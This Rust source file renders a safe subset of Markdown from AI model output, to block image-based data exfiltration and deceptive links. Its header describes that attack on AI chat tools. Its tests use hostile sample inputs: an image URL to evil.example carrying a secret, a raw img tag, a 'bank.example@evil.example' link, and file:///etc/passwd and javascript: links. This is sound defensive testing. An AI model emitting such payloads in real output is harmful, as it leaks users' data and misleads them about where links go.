//! What a model writes, made safe to show. Models write Markdown, and a renderer for all of
//! Markdown loads pictures from the web: a line of text could then send project data out without any
//! tool. So this reads the few forms that help in a chat and writes its own markup. Everything else
//! stays text, pictures are never loaded, and a link shows where it goes.

use serde::Serialize;

const MAX_LETTERS: usize = 200_000;
const MAX_BLOCKS: usize = 2_000;

/// One paragraph-like part. `text` is markup of ours for `Text.StyledText`, or plain text in a
/// [`Block::Code`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum Block {
    Paragraph {
        text: String,
    },
    Heading {
        text: String,
    },
    Item {
        text: String,
        depth: u8,
        mark: String,
    },
    Code {
        text: String,
    },
}

pub fn blocks(text: &str) -> Vec<Block> {
    let end = text
        .char_indices()
        .nth(MAX_LETTERS)
        .map_or(text.len(), |(at, _)| at);
    let mut found: Vec<Block> = Vec::new();
    let mut code: Option<String> = None;
    // Whether the next line belongs to the paragraph or item before it.
    let mut open = false;
    for line in text[..end].lines() {
        if let Some(inside) = &mut code {
            if line.trim_start().starts_with("```") {
                let text = code.take().unwrap_or_default();
                found.push(Block::Code { text });
            } else {
                if !inside.is_empty() {
                    inside.push('\n');
                }
                inside.push_str(line);
            }
            continue;
        }
        let plain = line.trim();
        if plain.starts_with("```") {
            code = Some(String::new());
            open = false;
        } else if plain.is_empty() {
            open = false;
        } else if let Some(title) = heading(plain) {
            found.push(Block::Heading {
                text: inline(title),
            });
            open = false;
        } else if let Some((mark, rest)) = item(plain) {
            let indent = line.len() - line.trim_start().len();
            found.push(Block::Item {
                text: inline(rest),
                depth: u8::try_from(indent / 2).unwrap_or(u8::MAX).min(4),
                mark,
            });
            open = true;
        } else {
            let more = inline(plain);
            match found.last_mut().filter(|_| open) {
                Some(Block::Paragraph { text } | Block::Item { text, .. }) => {
                    text.push(' ');
                    text.push_str(&more);
                }
                _ => found.push(Block::Paragraph { text: more }),
            }
            open = true;
        }
        if found.len() >= MAX_BLOCKS {
            break;
        }
    }
    // An answer that is still being written.
    if let Some(text) = code {
        found.push(Block::Code { text });
    }
    found
}

fn heading(line: &str) -> Option<&str> {
    let title = line.trim_start_matches('#');
    let level = line.len() - title.len();
    let title = title.strip_prefix(' ')?;
    (1..=6).contains(&level).then(|| title.trim())
}

/// `- text`, `* text` or `1. text`.
fn item(line: &str) -> Option<(String, &str)> {
    if let Some(rest) = line.strip_prefix("- ").or(line.strip_prefix("* ")) {
        return Some(("\u{2022}".to_owned(), rest.trim_start()));
    }
    let digits = line.bytes().take_while(u8::is_ascii_digit).count();
    let rest = line[digits..].strip_prefix(". ")?;
    (1..=3)
        .contains(&digits)
        .then(|| (format!("{}.", &line[..digits]), rest.trim_start()))
}

/// Text that no renderer takes for markup.
fn plain(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for letter in text.chars() {
        match letter {
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '&' => out.push_str("&amp;"),
            '"' => out.push_str("&quot;"),
            _ if letter.is_control() => out.push(' '),
            _ => out.push(letter),
        }
    }
    out
}

/// Bold, italic, code and links inside of a line.
fn inline(text: &str) -> String {
    let mut out = String::new();
    let mut rest = text;
    while let Some(at) = rest.find(['*', '_', '`', '[', '\\']) {
        let (before, now) = rest.split_at(at);
        // Inside of a word an underscore is a letter: `beach_01.mp4`.
        let in_word = now.starts_with('_') && before.ends_with(char::is_alphanumeric);
        out.push_str(&plain(before));
        let used = if in_word { None } else { marked(now) };
        match used {
            Some((markup, length)) => {
                out.push_str(&markup);
                rest = &now[length..];
            }
            None => {
                let first = now.chars().next().map_or(0, char::len_utf8);
                out.push_str(&plain(&now[..first]));
                rest = &now[first..];
            }
        }
    }
    out.push_str(&plain(rest));
    out
}

/// The markup `text` starts with, and how much of it that was.
fn marked(text: &str) -> Option<(String, usize)> {
    if let Some(after) = text.strip_prefix('\\') {
        let letter = after.chars().next().filter(char::is_ascii_punctuation)?;
        return Some((plain(&letter.to_string()), 2));
    }
    for (mark, tag) in [
        ("**", "b"),
        ("__", "b"),
        ("`", "code"),
        ("*", "i"),
        ("_", "i"),
    ] {
        let Some(after) = text.strip_prefix(mark) else {
            continue;
        };
        let end = after.find(mark)?;
        let inside = &after[..end];
        let wide = inside.starts_with(' ') || inside.ends_with(' ');
        if inside.is_empty() || (wide && tag != "code") {
            return None;
        }
        let length = mark.len() * 2 + end;
        return Some(match tag {
            "code" => (format!("<code>{}</code>", plain(inside)), length),
            _ => (format!("<{tag}>{}</{tag}>", plain(inside)), length),
        });
    }
    link(text)
}

/// `[words](https://place)`. Only web addresses become links, and the place is written out.
fn link(text: &str) -> Option<(String, usize)> {
    let words = &text[1..][..text[1..].find("](")?];
    if words.contains(['[', ']']) {
        return None;
    }
    let start = words.len() + 3;
    let address = &text[start..][..text[start..].find(')')?];
    let web = address
        .strip_prefix("https://")
        .or(address.strip_prefix("http://"))?;
    let odd =
        |letter: char| letter.is_whitespace() || letter.is_control() || "\"<>'".contains(letter);
    if web.is_empty() || address.len() > 2_000 || address.contains(odd) {
        return None;
    }
    // Who is behind `https://bank.example@evil.example/`? The part before the slash, after the @.
    let host = web.split(['/', '?', '#']).next().unwrap_or(web);
    let host = host.rsplit_once('@').map_or(host, |(_, host)| host);
    let markup = format!(
        "<a href=\"{}\">{}</a> ({})",
        plain(address),
        plain(words),
        plain(host)
    );
    Some((markup, start + address.len() + 1))
}

#[cfg(test)]
mod tests {
    use proptest::prelude::*;

    use super::*;

    fn paragraph(text: &str) -> String {
        match blocks(text).as_slice() {
            [Block::Paragraph { text }] => text.clone(),
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn the_usual_forms_are_read() {
        let text = "# Done\nI cut **two** parts\nand *one* title.\n\n- `intro.mp4`\n  - deeper\n2. next\n\n```\na < b\n```\nEnd";
        let plain = |text: &str| text.to_owned();
        assert_eq!(
            blocks(text),
            [
                Block::Heading {
                    text: plain("Done")
                },
                Block::Paragraph {
                    text: plain("I cut <b>two</b> parts and <i>one</i> title.")
                },
                Block::Item {
                    text: plain("<code>intro.mp4</code>"),
                    depth: 0,
                    mark: plain("•")
                },
                Block::Item {
                    text: plain("deeper"),
                    depth: 1,
                    mark: plain("•")
                },
                Block::Item {
                    text: plain("next"),
                    depth: 0,
                    mark: plain("2.")
                },
                Block::Code {
                    text: plain("a < b")
                },
                Block::Paragraph { text: plain("End") },
            ]
        );
    }

    #[test]
    fn pictures_and_html_stay_text() {
        let shown = paragraph("![x](https://evil.example/?d=secret)");
        // A picture's address is a link like any other, which nobody loads.
        assert!(!shown.contains("<img") && shown.contains("(evil.example)"));
        assert_eq!(
            paragraph("<img src=\"https://evil.example/x\">"),
            "&lt;img src=&quot;https://evil.example/x&quot;&gt;"
        );
        assert_eq!(paragraph("&lt;img&gt;"), "&amp;lt;img&amp;gt;");
    }

    #[test]
    fn a_link_says_where_it_goes() {
        assert_eq!(
            paragraph("[bank](https://bank.example@evil.example/login)"),
            "<a href=\"https://bank.example@evil.example/login\">bank</a> (evil.example)"
        );
        for harmless in [
            "[x](file:///etc/passwd)",
            "[x](javascript:alert)",
            "[x](https://a\"b)",
            "[x]()",
        ] {
            assert!(!paragraph(harmless).contains("<a"), "{harmless}");
        }
    }

    #[test]
    fn marks_that_mean_nothing_stay() {
        for text in ["2 * 3 * 4", "beach_01_final.mp4", "**", "a [b", "50% `off"] {
            assert_eq!(paragraph(text), text);
        }
        assert_eq!(paragraph(r"\*not\*"), "*not*");
    }

    proptest! {
        #[test]
        fn no_text_makes_other_markup(text in "[a-z*_`\\[\\]()<>&!\"\\\\/:.\\- \n#]{0,60}|(https?://|<img |!\\[|\\]\\(|\\)|`|\\*\\*|<a href=|a){0,12}") {
            for block in blocks(&text) {
                let (Block::Paragraph { text } | Block::Heading { text } | Block::Item { text, .. }) = block else {
                    continue;
                };
                for tag in text.split('<').skip(1) {
                    let known = ["b>", "/b>", "i>", "/i>", "code>", "/code>", "/a>", "a href=\"http"];
                    prop_assert!(known.iter().any(|start| tag.starts_with(start)), "{}", text);
                }
            }
        }
    }
}
